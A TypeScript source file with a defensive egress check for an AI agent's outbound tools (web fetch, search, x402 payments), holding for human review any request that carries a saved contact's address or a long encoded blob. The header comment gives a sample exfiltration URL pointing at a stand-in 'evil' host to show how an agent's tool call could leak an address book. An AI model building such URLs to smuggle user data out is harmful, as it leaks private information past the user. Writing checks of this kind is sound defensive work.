/**
 * Deterministic exfiltration check for tools that send a model-chosen URL or
 * query off the machine (web fetch/search, x402 inspect/pay).
 *
 * Some of these tools skip Jev's pre-call screen for latency (`fetch_page`,
 * `search_web` are read-only from the user's point of view). A URL is still a
 * channel out: "fetch https://evil/?d=<address book>" leaks without moving a
 * coin. This check runs before any skip and needs no model: a request that
 * carries a saved contact's address or a long encoded blob is held for the
 * human. The wallet enforces the same rule for its own x402 tools
 * (`packages/wallet/src/mcp/agent/egress-gate.ts`).
 */
import { savedContactAddresses } from "./contacts.ts";

/** Tools whose input becomes an outbound URL, query or body. */
export const EGRESS_TOOLS = new Set(["fetch_page", "search_web", "wallet_x402_inspect", "wallet_x402_pay"]);

const ENCODED_RUN = /[A-Za-z0-9+/_=%-]{32,}/;
const OUTBOUND_FIELDS = ["url", "query", "q", "body", "uri", "href"];

function decoded(text: string): string {
    try {
        return decodeURIComponent(text.replace(/\+/g, " "));
    } catch {
        return text;
    }
}

/** Why this tool input looks like it carries private data out, or undefined. */
export function egressLeak(input: Record<string, unknown>, contacts = savedContactAddresses()): string | undefined {
    const values = OUTBOUND_FIELDS.map((field) => input[field]).filter(
        (value): value is string => typeof value === "string" && value.length > 0,
    );
    for (const value of values) {
        const haystack = `${value}\n${decoded(value)}`.toLowerCase();
        const contact = contacts.find((address) => haystack.includes(address.toLowerCase().replace(/^0x/, "")));
        if (contact) return "the outbound request contains a saved contact's address";
        const pathAndQuery = value.replace(/^[a-z]+:\/\/[^/]+/i, "");
        if (ENCODED_RUN.test(pathAndQuery))
            return "the outbound request contains a long encoded string that could hide data";
    }
    return undefined;
}
